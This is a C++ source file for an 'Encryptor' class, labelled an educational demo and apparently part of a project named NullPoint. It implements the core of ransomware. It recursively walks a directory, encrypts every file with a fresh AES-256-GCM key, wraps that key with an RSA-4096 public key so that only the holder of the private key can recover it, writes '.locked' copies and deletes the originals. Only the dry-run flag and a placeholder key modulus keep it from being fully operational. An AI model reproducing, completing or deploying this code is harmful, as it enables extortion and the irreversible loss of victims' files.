#include "encryptor.hpp"
#include "crypto.h"
#include <iostream>
#include <fstream>
#include <filesystem>
#include <random>
#include <algorithm>
#include <cstring>
#include <iomanip>

namespace fs = std::filesystem;

/**
 * Encryptor Constructor
 * Initializes the target public key and sets operational flags.
 */
Encryptor::Encryptor(bool dry_run, bool secure_wipe, bool verbose) 
    : dry_run(dry_run), secure_wipe(secure_wipe), verbose(verbose) {
    
    // In a production environment, this would be loaded from a PEM file.
    // For this educational demo, we use a fixed placeholder modulus.
    memset(public_key_n, 0xBB, 512); 
    public_key_n[0] = 0xAF; 
}

/**
 * Helper to display binary data as a hex string for the --verbose flag.
 */
static void print_hex(const std::string& label, const uint8_t* data, size_t len) {
    std::cout << "    " << label << ": ";
    for (size_t i = 0; i < len; ++i) {
        std::cout << std::hex << std::setw(2) << std::setfill('0') << (int)data[i];
    }
    std::cout << std::dec << std::endl;
}

/**
 * Recursively traverses the directory and processes each file.
 */
void Encryptor::process_directory(const fs::path& path) {
    for (const auto& entry : fs::recursive_directory_iterator(path)) {
        if (entry.is_regular_file()) {
            std::string filename = entry.path().filename().string();
            
            // Safety Check: Skip already encrypted files and project binaries
            if (entry.path().extension() == ".locked") continue;
            if (filename == "NullPoint" || filename == "CMakeCache.txt") continue;

            encrypt_file(entry.path());
        }
    }
}

/**
 * Core Encryption Pipeline for a single file.
 */
void Encryptor::encrypt_file(const fs::path& file_path) {
    std::ifstream in(file_path, std::ios::binary);
    if (!in) {
        std::cerr << "      [!] Failed to open: " << file_path.filename() << std::endl;
        return;
    }

    // --- PHASE 1: Key Generation ---
    // We generate a unique AES-256 key and a 96-bit nonce (IV) for every file.
    uint8_t aes_key[32];
    uint8_t iv[12];
    std::random_device rd;
    std::mt19937 gen(rd());
    std::uniform_int_distribution<uint16_t> dist(0, 255);
    
    for(int i=0; i<32; ++i) aes_key[i] = (uint8_t)dist(gen);
    for(int i=0; i<12; ++i) iv[i] = (uint8_t)dist(gen);

    if (verbose) {
        std::cout << "  [+] Processing: " << file_path.filename() << std::endl;
        print_hex("Generated AES Key", aes_key, 32);
        print_hex("Generated IV", iv, 12);
    }

    // --- PHASE 2: RSA Key Wrapping ---
    // The AES key is encrypted with the RSA public key so only the holder
    // of the private key can ever recover it.
    FileHeader header;
    memcpy(header.magic, "NULLPT1", 8);
    memcpy(header.iv, iv, 12);
    rsa_4096_encrypt(public_key_n, aes_key, 32, header.encrypted_key);

    if (verbose) {
        print_hex("RSA Wrapped Key (Snippet)", header.encrypted_key, 32);
    }

    // --- PHASE 3: Content Encryption ---
    // We use the hardware-accelerated AES-GCM engine to encrypt the file content.
    AES256Context ctx;
    aes256_init_key(&ctx, aes_key);

    // Read file into memory (simplified for demo; use streaming for massive files)
    std::vector<uint8_t> buffer((std::istreambuf_iterator<char>(in)), std::istreambuf_iterator<char>());
    in.close();

    std::vector<uint8_t> ciphertext(buffer.size());
    aes_256_gcm_encrypt(&ctx, iv, buffer.data(), buffer.size(), ciphertext.data(), header.tag);

    if (verbose) {
        print_hex("GCM Auth Tag", header.tag, 16);
    }

    // --- PHASE 4: Finalization ---
    if (dry_run) {
        std::cout << "  [DRY RUN] Simulating write for: " << file_path.filename() << std::endl;
    } else {
        fs::path out_path = file_path;
        out_path += ".locked";
        std::ofstream out(out_path, std::ios::binary);
        
        out.write((char*)&header, sizeof(header));
        out.write((char*)ciphertext.data(), ciphertext.size());
        out.close();

        fs::remove(file_path);
        std::cout << "  [*] Encrypted: " << file_path.filename() << " -> " << out_path.filename();
        if (secure_wipe) std::cout << " (Memory Sanitized)";
        std::cout << std::endl;
    }

    // --- PHASE 5: Secure Cleanup ---
    // If enabled, we overwrite the sensitive buffers in RAM to prevent recovery.
    if (secure_wipe) {
        secure_wipe_memory(aes_key, 32);
        secure_wipe_memory(&ctx, sizeof(ctx));
        secure_wipe_memory(buffer.data(), buffer.size());
    }
}
